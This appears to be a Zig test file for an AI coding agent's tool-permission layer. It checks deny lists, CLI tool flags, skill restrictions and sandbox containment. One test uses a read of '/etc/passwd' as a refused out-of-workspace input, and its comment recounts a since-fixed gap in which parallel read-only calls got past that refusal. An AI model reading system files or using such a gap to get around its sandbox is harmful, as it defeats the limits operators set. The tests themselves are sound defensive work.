            .description = try testing.allocator.dupe(u8, ""),
            .system_prompt = try testing.allocator.dupe(u8, "p"),
            .model = try testing.allocator.dupe(u8, ""),
            .mode = .execution,
            .tools = agent_tools_list,
            .scope = .workspace,
            .source_path = try testing.allocator.dupe(u8, "x"),
            .mcp_servers = &.{},
            .disallowed_tools = &.{},
            .skills = &.{},
            .effort = try testing.allocator.dupe(u8, ""),
            .permission_mode = try testing.allocator.dupe(u8, ""),
            .max_turns = null,
            .memory = try testing.allocator.dupe(u8, ""),
            .hooks_json = try testing.allocator.dupe(u8, ""),
            .color = try testing.allocator.dupe(u8, ""),
        };
        defer agent.deinit(testing.allocator);

        const visibility = ToolVisibility.resolve(&cfg, null, "/repo", agent, false);
        const kept = try filterToolNames(testing.allocator, &names, visibility);
        defer tool_registry.freeToolNames(testing.allocator, kept);
        try testing.expectEqual(@as(usize, 1), kept.len);
        try testing.expectEqualStrings("mcp__bench__fetch", kept[0]);
    }
}

test "bench-r16-r2: the name-only seams honour a definition that narrows with disallowedTools alone" {
    // The regression: `ToolVisibility.allows` kept the pre-`restrictsTools`
    // gate (`tools.len > 0 and !allowsAllTools`), so for the two shapes that
    // predicate reads as "no narrowing" -- a definition with ONLY
    // `disallowedTools`, and `tools: ["*"]` plus a deny entry -- the DEFERRED
    // half of the tool set was not filtered at all: the denied MCP tool was
    // still named to the model in the MCP system reminder, and `ToolSearch`
    // still served its schema on request.
    const config_mod = @import("core/config.zig");
    const names = [_][]const u8{ "mcp__bench__echo", "mcp__bench__fetch" };

    const cases = [_]struct {
        tools: []const []const u8,
        disallowed: []const []const u8,
    }{
        // A deny list and nothing else.
        .{ .tools = &.{}, .disallowed = &.{"mcp__bench__echo"} },
        // The same hole from the other direction: a wildcard plus a deny.
        .{ .tools = &.{"*"}, .disallowed = &.{"mcp__bench__echo"} },
        // "Same format as `tools`", and a specifier "still removes the whole
        // tool" -- so this spelling has to reach the name list too.
        .{ .tools = &.{}, .disallowed = &.{"mcp__bench__echo(x)"} },
    };

    for (cases) |c| {
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);

        var agent = try searchToolTestAgent(c.tools);
        defer agent.deinit(testing.allocator);
        testing.allocator.free(agent.disallowed_tools);
        const deny = try testing.allocator.alloc([]u8, c.disallowed.len);
        for (c.disallowed, 0..) |entry, i| deny[i] = try testing.allocator.dupe(u8, entry);
        agent.disallowed_tools = deny;

        const visibility = ToolVisibility.resolve(&cfg, null, "/repo", agent, false);

        // What `ToolSearch` asks before it serves a schema
        // (`dispatchFilter` -> this predicate).
        try testing.expect(!visibility.allows("mcp__bench__echo"));
        // Non-vacuous: the sibling the definition says nothing about is still
        // advertised, so this is a subtraction and not an empty tool set.
        try testing.expect(visibility.allows("mcp__bench__fetch"));

        // ...and the deferred NAME list the MCP system reminder carries.
        const kept = try filterToolNames(testing.allocator, &names, visibility);
        defer tool_registry.freeToolNames(testing.allocator, kept);
        try testing.expectEqual(@as(usize, 1), kept.len);
        try testing.expectEqualStrings("mcp__bench__fetch", kept[0]);
    }
}

test "bench-r16-r2: a definition that drops Bash with disallowedTools alone restores the search tools" {
    // Arm (4) of the search-tool restore carried the same stale predicate, so
    // a subagent that removed Bash through `disallowedTools` -- rather than by
    // leaving it off a `tools:` list -- was left with neither Bash nor the
    // search tools it stands in for.
    if (!tool_registry.search_tools_out_of_default_set) return error.SkipZigTest;
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    var agent = try searchToolTestAgent(&.{});
    defer agent.deinit(testing.allocator);
    testing.allocator.free(agent.disallowed_tools);
    const deny = try testing.allocator.alloc([]u8, 1);
    deny[0] = try testing.allocator.dupe(u8, "Bash(git push *)");
    agent.disallowed_tools = deny;

    try testing.expect(!agents_mod.allowsTool(&agent, "Bash"));
    const search = resolveSearchTools(&cfg, null, "/repo", agent, false, &.{});
    try testing.expect(search.glob);
    try testing.expect(search.grep);
}

/// An `AgentSpec` whose `tools:` list is `tools`, allocated from
/// `testing.allocator`. Caller `deinit`s it.
fn searchToolTestAgent(tools: []const []const u8) !agents_mod.AgentSpec {
    const list = try testing.allocator.alloc([]u8, tools.len);
    for (tools, 0..) |name, i| list[i] = try testing.allocator.dupe(u8, name);
    return agents_mod.AgentSpec{
        .name = try testing.allocator.dupe(u8, "searcher"),
        .description = try testing.allocator.dupe(u8, ""),
        .system_prompt = try testing.allocator.dupe(u8, "p"),
        .model = try testing.allocator.dupe(u8, ""),
        .mode = .execution,
        .tools = list,
        .scope = .workspace,
        .source_path = try testing.allocator.dupe(u8, "x"),
        .mcp_servers = &.{},
        .disallowed_tools = &.{},
        .skills = &.{},
        .effort = try testing.allocator.dupe(u8, ""),
        .permission_mode = try testing.allocator.dupe(u8, ""),
        .max_turns = null,
        .memory = try testing.allocator.dupe(u8, ""),
        .hooks_json = try testing.allocator.dupe(u8, ""),
        .color = try testing.allocator.dupe(u8, ""),
    };
}

test "bench-r14: a settings allow rule does not restore the search tools" {
    // The defect this pins: `Glob` and `Grep` sat unconditionally in the
    // always-loaded set, so every macOS/Linux request paid ~2.7 KB for two
    // tool definitions the documented default leaves out -- and no rule
    // source could change that, including the one source the docs single out
    // as having no effect. "An allow rule in a settings file doesn't have
    // this effect" (tools-reference, "Glob tool behavior").
    if (!tool_registry.search_tools_out_of_default_set) return error.SkipZigTest;
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();
    // The exact shape of the failing scenario: Glob, Grep and Bash all
    // allowed in a settings file, no CLI flag at all.
    try rules.addRuleString(.allow, .global, "Glob", "settings.json", "project");
    try rules.addRuleString(.allow, .global, "Grep", "settings.json", "project");
    try rules.addRuleString(.allow, .global, "Bash", "settings.json", "project");

    const search = resolveSearchTools(&cfg, &rules, "/repo", null, false, &.{});
    try testing.expect(!search.glob);
    try testing.expect(!search.grep);
    // Non-vacuous in the same direction the scenario is: the shell the
    // search tools stand in for on this platform is still there, so this is
    // a withdrawal of two tools and not an empty tool set.
    const visibility = ToolVisibility.resolve(&cfg, &rules, "/repo", null, false);
    try testing.expect(visibility.allows("Bash"));
}

test "bench-r14: each documented arm restores the search tools it names" {
    if (!tool_registry.search_tools_out_of_default_set) return error.SkipZigTest;
    const config_mod = @import("core/config.zig");

    {
        // "naming either tool in `--allowedTools` restores both"
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        testing.allocator.free(cfg.allowed_tools);
        cfg.allowed_tools = try testing.allocator.dupe(u8, "Glob");
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{});
        try testing.expect(search.glob);
        try testing.expect(search.grep);
    }

    {
        // "With `--tools` you get the ones you list" -- so the same name on
        // the other flag must NOT pull its sibling in.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        testing.allocator.free(cfg.tools_allowlist);
        cfg.tools_allowlist = try testing.allocator.dupe(u8, "Bash,Glob");
        cfg.tools_flag_set = true;
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{});
        try testing.expect(search.glob);
        try testing.expect(!search.grep);
    }

    {
        // `--tools default` and a `--tools` list naming neither are the base
        // set, which is the set with neither tool.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        testing.allocator.free(cfg.tools_allowlist);
        cfg.tools_allowlist = try testing.allocator.dupe(u8, "default");
        cfg.tools_flag_set = true;
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{});
        try testing.expect(!search.glob);
        try testing.expect(!search.grep);
    }

    {
        // "the `--disallowedTools` flag ... removes `Bash` from the session"
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        testing.allocator.free(cfg.disallowed_tools);
        cfg.disallowed_tools = try testing.allocator.dupe(u8, "Bash");
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{});
        try testing.expect(search.glob);
        try testing.expect(search.grep);
    }

    {
        // "A permissions deny rule ... removes `Bash`", tool-position glob
        // included -- the same predicate the removal pass asks.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        var rules = permission_rules_mod.Store.init(testing.allocator);
        defer rules.deinit();
        try rules.addRuleString(.deny, .global, "Bash", "settings.json", "project");
        const search = resolveSearchTools(&cfg, &rules, "/repo", null, false, &.{});
        try testing.expect(search.glob);
        try testing.expect(search.grep);

        // A SCOPED deny leaves Bash advertised, so it restores nothing --
        // the same asymmetry `denyRulesRemoveTool` already enforces.
        var scoped_cfg = try config_mod.Config.init(testing.allocator);
        defer scoped_cfg.deinit(testing.allocator);
        var scoped = permission_rules_mod.Store.init(testing.allocator);
        defer scoped.deinit();
        try scoped.addRuleString(.deny, .global, "Bash(rm *)", "settings.json", "project");
        const still_withdrawn = resolveSearchTools(&scoped_cfg, &scoped, "/repo", null, false, &.{});
        try testing.expect(!still_withdrawn.glob);
        try testing.expect(!still_withdrawn.grep);
    }

    {
        // "or `--restricted` removes `Bash` from the session" -- and its
        // documented escape hatch puts it back, which withdraws the search
        // tools again.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        cfg.restricted = true;
        try testing.expect(resolveSearchTools(&cfg, null, "/repo", null, false, &.{}).grep);

        testing.allocator.free(cfg.tools_allowlist);
        cfg.tools_allowlist = try testing.allocator.dupe(u8, "Bash");
        cfg.tools_flag_set = true;
        const kept_bash = resolveSearchTools(&cfg, null, "/repo", null, false, &.{});
        try testing.expect(!kept_bash.glob);
        try testing.expect(!kept_bash.grep);
    }

    {
        // "A subagent lists `Glob` or `Grep` in its `tools` field and leaves
        // out `Bash`. The listed tools come back" -- Grep only, here.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        var agent = try searchToolTestAgent(&.{ "Read", "Grep" });
        defer agent.deinit(testing.allocator);
        const search = resolveSearchTools(&cfg, null, "/repo", agent, false, &.{});
        try testing.expect(!search.glob);
        try testing.expect(search.grep);

        // The same list WITH Bash on it restores nothing: the documented
        // condition is that the agent leaves the shell out.
        var with_bash = try searchToolTestAgent(&.{ "Read", "Grep", "Bash" });
        defer with_bash.deinit(testing.allocator);
        const shell_agent = resolveSearchTools(&cfg, null, "/repo", with_bash, false, &.{});
        try testing.expect(!shell_agent.grep);

        // And an agent with no `tools:` list inherits the session's set,
        // which on this platform is the withdrawn one.
        var open_agent = try searchToolTestAgent(&.{});
        defer open_agent.deinit(testing.allocator);
        try testing.expect(!resolveSearchTools(&cfg, null, "/repo", open_agent, false, &.{}).grep);
    }

    {
        // zcode's own route to a shell-less round: plan, review and
        // brainstorm advertise the read-only set, and `Bash` is not in it.
        // Without this arm a planning turn could neither run `grep` nor call
        // `Grep`, so it could only read files it had already been told about.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        try testing.expect(!isReadOnlyTool("Bash"));
        const search = resolveSearchTools(&cfg, null, "/repo", null, true, &.{});
        try testing.expect(search.glob);
        try testing.expect(search.grep);
    }
}

test "bench-r17: the task-tracking tools follow the active model, not the config default" {
    // "The task-tracking tools, TaskCreate, TaskGet, TaskUpdate, TaskList, and
    // TodoWrite, are available by default only on Opus 4.7, Sonnet 4.6, Haiku
    // 4.5, and earlier models. ... The same applies to a model ID Claude Code
    // doesn't recognize, such as a custom model name served through an LLM
    // gateway." (tools-reference, "Task tool availability".)
    const config_mod = @import("core/config.zig");
    env_mod.clearOverrides();
    defer env_mod.clearOverrides();

    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    // The model axis, with no flag and no env var in play. `cfg.default_model`
    // is deliberately NOT read: the argument is the active model, so a
    // `/model` switch moves the answer on the next round.
    try testing.expect(resolveTaskTrackingTools(&cfg, "claude-sonnet-4-5-20250929"));
    try testing.expect(resolveTaskTrackingTools(&cfg, "claude-opus-4-6"));
    try testing.expect(!resolveTaskTrackingTools(&cfg, "bench-gateway-model-v1"));
    try testing.expect(!resolveTaskTrackingTools(&cfg, "claude-opus-5"));

    // Opt-in 1: "Export CLAUDE_CODE_ENABLE_TODO_TOOLS=1 ... Claude Code then
    // provides the same tools on every model and every provider."
    try env_mod.setOverride(task_tool_models.ENABLE_TODO_TOOLS_ENV, "1");
    try testing.expect(resolveTaskTrackingTools(&cfg, "bench-gateway-model-v1"));
    env_mod.clearOverrides();
    try testing.expect(!resolveTaskTrackingTools(&cfg, "bench-gateway-model-v1"));

    // Opt-in 2: "Name one of the tools in --allowedTools, for example
    // `claude --allowedTools TaskCreate`." Any one of the five is enough --
    // which arm the session then gets is still CLAUDE_CODE_ENABLE_TASKS's
    // decision, not this one's.
    {
        var allowed = try config_mod.Config.init(testing.allocator);
        defer allowed.deinit(testing.allocator);
        testing.allocator.free(allowed.allowed_tools);
        allowed.allowed_tools = try testing.allocator.dupe(u8, "TaskCreate");
        try testing.expect(resolveTaskTrackingTools(&allowed, "bench-gateway-model-v1"));

        testing.allocator.free(allowed.allowed_tools);
        allowed.allowed_tools = try testing.allocator.dupe(u8, "TodoWrite");
        try testing.expect(resolveTaskTrackingTools(&allowed, "bench-gateway-model-v1"));

        // A different tool on the same flag is not an opt-in.
        testing.allocator.free(allowed.allowed_tools);
        allowed.allowed_tools = try testing.allocator.dupe(u8, "Read");
        try testing.expect(!resolveTaskTrackingTools(&allowed, "bench-gateway-model-v1"));
    }

    // Opt-in 3: "List the tools in --tools, which restricts the session's
    // built-in tools to the ones it names."
    {
        var listed = try config_mod.Config.init(testing.allocator);
        defer listed.deinit(testing.allocator);
        testing.allocator.free(listed.tools_allowlist);
        listed.tools_allowlist = try testing.allocator.dupe(u8, "Bash,Read,Write,TaskCreate,TaskUpdate,TaskGet,TaskList");
        listed.tools_flag_set = true;
        try testing.expect(resolveTaskTrackingTools(&listed, "bench-gateway-model-v1"));

        // `--tools` naming none of them is not an opt-in, and neither is the
        // literal `default` -- that is the base set, which is what the model
        // gate decides.
        testing.allocator.free(listed.tools_allowlist);
        listed.tools_allowlist = try testing.allocator.dupe(u8, "Bash,Read,Write");
        try testing.expect(!resolveTaskTrackingTools(&listed, "bench-gateway-model-v1"));
        testing.allocator.free(listed.tools_allowlist);
        listed.tools_allowlist = try testing.allocator.dupe(u8, "default");
        try testing.expect(!resolveTaskTrackingTools(&listed, "bench-gateway-model-v1"));

        // And an unset flag never reads whatever is left in the field.
        listed.tools_flag_set = false;
        testing.allocator.free(listed.tools_allowlist);
        listed.tools_allowlist = try testing.allocator.dupe(u8, "TaskCreate");
        try testing.expect(!resolveTaskTrackingTools(&listed, "bench-gateway-model-v1"));
    }

    // Deliberately not an opt-in: an allow rule in a settings file. The flag
    // is what the docs name, the same divergence the search-tool restore
    // documents.
    {
        var rules = permission_rules_mod.Store.init(testing.allocator);
        defer rules.deinit();
        try rules.addRuleString(.allow, .global, "TaskCreate", "settings.json", "project");
        try testing.expect(!resolveTaskTrackingTools(&cfg, "bench-gateway-model-v1"));
    }
}

test "bench-r18: resolveNamedTools reports the --tools allowlist only when it narrows" {
    // The three arms `isToolBlockedByCliFlags` already distinguishes, now
    // asked from the PROMOTION side as well: only a non-empty, non-`default`
    // list has names to promote into the advertised set. The other arms leave
    // the base set alone (not passed, `default`) or empty it outright
    // (`--tools ""`), and neither has anything to add.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    // Not passed: nothing to promote, whatever is left in the field.
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "Bash,ExitWorktree");
    cfg.tools_flag_set = false;
    try testing.expect(resolveNamedTools(&cfg) == null);

    // Passed with a narrowing list: that list, verbatim.
    cfg.tools_flag_set = true;
    try testing.expectEqualStrings("Bash,ExitWorktree", resolveNamedTools(&cfg).?);

    // `default` is the base set.
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "default");
    try testing.expect(resolveNamedTools(&cfg) == null);
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "DEFAULT");
    try testing.expect(resolveNamedTools(&cfg) == null);

    // `--tools ""` disables every tool: a pure subtraction, nothing promoted.
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "  ");
    try testing.expect(resolveNamedTools(&cfg) == null);
}

test "bench-r18: --tools keeps subtracting while it promotes" {
    // The promotion is additive ONLY. Every other flag still removes, so a
    // name in both `--tools` and `--disallowedTools` ends up with no tool --
    // the "nothing more" half of the flag's contract, unchanged.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try testing.allocator.dupe(u8, "Bash,Read,ExitWorktree");
    cfg.tools_flag_set = true;

    try testing.expect(!isToolBlockedByCliFlags(&cfg, "ExitWorktree"));
    // A tool the list leaves out is still removed.
    try testing.expect(isToolBlockedByCliFlags(&cfg, "EnterWorktree"));

    testing.allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try testing.allocator.dupe(u8, "ExitWorktree");
    try testing.expect(isToolBlockedByCliFlags(&cfg, "ExitWorktree"));
}

test "bench-r14: a skill restriction that drops Bash restores the search tools it names" {
    // The defect this pins: a skill's `allowed-tools` is a HARD dispatch gate
    // (`AgentRuntime.blockedBySkillRestriction`), so a skill that leaves
    // `Bash` off the list is a round with no shell -- exactly the condition
    // arms (3) and (4) exist for. The resolver could not see that layer, so
    // the bundled `debug` skill got no `Glob`, no `Grep` and no `Bash`: a
    // turn with no way to search the repository at all, reading a prompt
    // that told it to run `grep` through a tool it would be refused.
    if (!tool_registry.search_tools_out_of_default_set) return error.SkipZigTest;
    const config_mod = @import("core/config.zig");
    const bundled = @import("core/bundled_skills.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    {
        // The bundled `debug` skill's own frontmatter, read from the list
        // rather than retyped, so renaming a tool there cannot leave this
        // test pinning a surface the skill no longer declares.
        const debug = bundled.findByName("debug").?;
        const surface = SkillToolSurface{ .allowed_tools = debug.allowed_tools };
        try testing.expect(surface.blocks("Bash"));
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{surface});
        try testing.expect(search.glob);
        try testing.expect(search.grep);
    }

    {
        // `explain-usage` names only `Grep`, and gets only `Grep` -- the same
        // "you get the ones you list" bargain arm (4) strikes, and the only
        // honest answer: `Glob` would be refused at dispatch by this very
        // list, so advertising it would buy a wasted round.
        const usage = bundled.findByName("explain-usage").?;
        const surface = SkillToolSurface{ .allowed_tools = usage.allowed_tools };
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{surface});
        try testing.expect(!search.glob);
        try testing.expect(search.grep);
    }

    {
        // A list that keeps the shell restores nothing: the documented
        // condition is that the restriction leaves `Bash` out.
        const surface = SkillToolSurface{ .allowed_tools = &.{ "Read", "Grep", "Bash" } };
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{surface});
        try testing.expect(!search.glob);
        try testing.expect(!search.grep);
    }

    {
        // The deny-list half: `disallowed-tools: Bash` blocks neither search
        // tool, so both come back -- arm (3)'s reasoning, one layer down.
        const surface = SkillToolSurface{ .disallowed_tools = &.{"Bash"} };
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{surface});
        try testing.expect(search.glob);
        try testing.expect(search.grep);

        // ...and a deny-list that names a search tool too does not hand that
        // one back.
        const narrower = SkillToolSurface{ .disallowed_tools = &.{ "Bash", "Glob" } };
        const partial = resolveSearchTools(&cfg, null, "/repo", null, false, &.{narrower});
        try testing.expect(!partial.glob);
        try testing.expect(partial.grep);
    }

    {
        // An unrestricted skill is not a restriction: it restores nothing,
        // the same way an agent with no `tools:` list does.
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{.{}});
        try testing.expect(!search.glob);
        try testing.expect(!search.grep);
    }

    {
        // The two layers compose the way the dispatch gate composes them: a
        // tool has to clear BOTH, so a turn-scoped deny-list narrows what the
        // session-scoped allow-list restored.
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{
            .{ .disallowed_tools = &.{"Glob"} },
            .{ .allowed_tools = &.{ "Read", "Grep", "Glob" } },
        });
        try testing.expect(!search.glob);
        try testing.expect(search.grep);
    }
}

test "bench-r14: a skill restriction never takes back a search tool another arm restored" {
    // The direction this fix deliberately does NOT go. A skill restriction is
    // enforced when the call is made and does not shrink the advertised tool
    // list -- the behaviour
    // `skills-commands-agents/skill-disallowed-tools-refuses-the-call`
    // calibrated against the reference, and the reason `Bash` itself still
    // ships in a `/debug` request. So a skill that refuses `Glob` alongside
    // `--restricted` keeps the `Glob` arm (3) restored, and that call is
    // refused by the skill rather than by the tool's absence.
    if (!tool_registry.search_tools_out_of_default_set) return error.SkipZigTest;
    const config_mod = @import("core/config.zig");
    const bundled = @import("core/bundled_skills.zig");
    const usage = SkillToolSurface{
        .allowed_tools = bundled.findByName("explain-usage").?.allowed_tools,
    };
    try testing.expect(usage.blocks("Glob"));

    {
        // Arm (3), via `--restricted`.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        cfg.restricted = true;
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{usage});
        try testing.expect(search.glob);
        try testing.expect(search.grep);
    }

    {
        // Arm (2), via `--allowedTools Grep` -- "either name restores both",
        // and the skill does not take the other one back out.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        testing.allocator.free(cfg.allowed_tools);
        cfg.allowed_tools = try testing.allocator.dupe(u8, "Grep");
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{usage});
        try testing.expect(search.glob);
        try testing.expect(search.grep);
    }

    {
        // Arm (1), via `--tools`: the operator named both, and a skill whose
        // list names neither does not withdraw them.
        var cfg = try config_mod.Config.init(testing.allocator);
        defer cfg.deinit(testing.allocator);
        testing.allocator.free(cfg.tools_allowlist);
        cfg.tools_allowlist = try testing.allocator.dupe(u8, "Bash,Glob,Grep");
        cfg.tools_flag_set = true;
        const search = resolveSearchTools(&cfg, null, "/repo", null, false, &.{
            .{ .allowed_tools = &.{"Read"} },
        });
        try testing.expect(search.glob);
        try testing.expect(search.grep);
    }
}

test "bench-r9 mcp-tool-advertisement: denying ToolSearch is still what loads MCP tools upfront" {
    // The deferral policy asks `visibility.allows("ToolSearch")` where it used
    // to ask a bespoke `toolSearchReachable`: one predicate for both halves of
    // the round, so they cannot disagree.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    var rules = permission_rules_mod.Store.init(testing.allocator);
    defer rules.deinit();

    try testing.expect(ToolVisibility.resolve(&cfg, &rules, "/repo", null, false).allows("ToolSearch"));

    try rules.addRuleString(.deny, .global, "ToolSearch", "settings.json", "project");
    try testing.expect(!ToolVisibility.resolve(&cfg, &rules, "/repo", null, false).allows("ToolSearch"));
}

test "cli-flags-missed-113/117: --brief gates SendUserMessage, off by default" {
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    // Default (no --brief): SendUserMessage is hidden; every other tool
    // (including the unrelated, always-available AttachContext) is not.
    try testing.expect(isToolBlockedByCliFlags(&cfg, "SendUserMessage"));
    try testing.expect(isToolBlockedByCliFlags(&cfg, "send_user_message"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "AttachContext"));
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "Bash"));

    const schemas = [_]types.ToolSchema{
        .{ .name = "AttachContext", .description = "d", .json_schema = "{}" },
        .{ .name = "SendUserMessage", .description = "d", .json_schema = "{}" },
    };
    {
        const filtered = try filterByCliToolFlags(testing.allocator, &schemas, &cfg);
        defer {
            for (filtered) |s| {
                testing.allocator.free(s.name);
                testing.allocator.free(s.description);
                testing.allocator.free(s.json_schema);
            }
            testing.allocator.free(filtered);
        }
        try testing.expectEqual(@as(usize, 1), filtered.len);
        try testing.expectEqualStrings("AttachContext", filtered[0].name);
    }

    // --brief: SendUserMessage is now advertised too.
    cfg.brief = true;
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "SendUserMessage"));
    {
        const filtered = try filterByCliToolFlags(testing.allocator, &schemas, &cfg);
        defer {
            for (filtered) |s| {
                testing.allocator.free(s.name);
                testing.allocator.free(s.description);
                testing.allocator.free(s.json_schema);
            }
            testing.allocator.free(filtered);
        }
        try testing.expectEqual(@as(usize, 2), filtered.len);
    }
}

test "cli-flags-04: executeToolCall denies a call to a tool excluded by --tools" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const cwd = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.tools_allowlist);
    cfg.tools_allowlist = try alloc.dupe(u8, "Read");
    cfg.tools_flag_set = true;

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = true,
    };

    var trace = try executeToolCall(ctx, "Bash", "command=echo hi");
    defer trace.deinit(alloc);
    try testing.expectEqual(types.RiskTier.BLOCKED, trace.risk);
    try testing.expect(!trace.executed);
    try testing.expect(std.mem.indexOf(u8, trace.output, "--allowedTools/--disallowedTools/--tools") != null);
}

test "decide_only authorizes without dispatching, and still refuses an out-of-workspace read" {
    // This is the gate the parallel read-only batch runs on the main thread.
    // The batch used to call tool_dispatch directly, so a `Read` outside the
    // workspace -- refused when it arrived alone -- executed as soon as a
    // second read-only call was emitted beside it.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const cwd = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);
    const rt = @import("zcode_runtime");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "inside.txt", .data = "hello" });

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "workspace-write");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = true,
        .decide_only = true,
    };

    // In-workspace read: authorized, and NOT executed -- the caller (the batch
    // pool) is what runs it.
    var allowed = try executeToolCall(ctx, "Read", "file_path=inside.txt");
    defer allowed.deinit(alloc);
    try testing.expect(isAuthorizedNotExecuted(allowed));
    try testing.expect(!allowed.executed);

    // Out-of-workspace read: refused by sandbox containment, so it never
    // reaches the pool. The refusal is a real trace, not an approval.
    var blocked = try executeToolCall(ctx, "Read", "file_path=/etc/passwd");
    defer blocked.deinit(alloc);
    try testing.expect(!isAuthorizedNotExecuted(blocked));
    try testing.expectEqual(types.RiskTier.BLOCKED, blocked.risk);
    try testing.expect(std.mem.indexOf(u8, blocked.output, "outside workspace") != null);
}

test "parallel eligibility excludes the tools the runtime intercepts and HttpRequest" {
    // The pool can only call the dispatch layer: a Skill renders its body into
    // the conversation and can fork a sub-agent, which the runtime does before
    // the generic gate, and HttpRequest(method=POST) is not read-only at all.
    try testing.expect(isParallelEligible("Read"));
    try testing.expect(isParallelEligible("Grep"));
    try testing.expect(!isParallelEligible("Skill"));
    try testing.expect(!isParallelEligible("skill"));
    try testing.expect(!isParallelEligible("Command"));
    try testing.expect(!isParallelEligible("HttpRequest"));
    try testing.expect(!isParallelEligible("http_request"));
    // Plan mode's "no side effects" contract is the same set.
    try testing.expect(!isReadOnlyTool("HttpRequest"));
    try testing.expect(!isReadOnlyTool("http_request"));
}

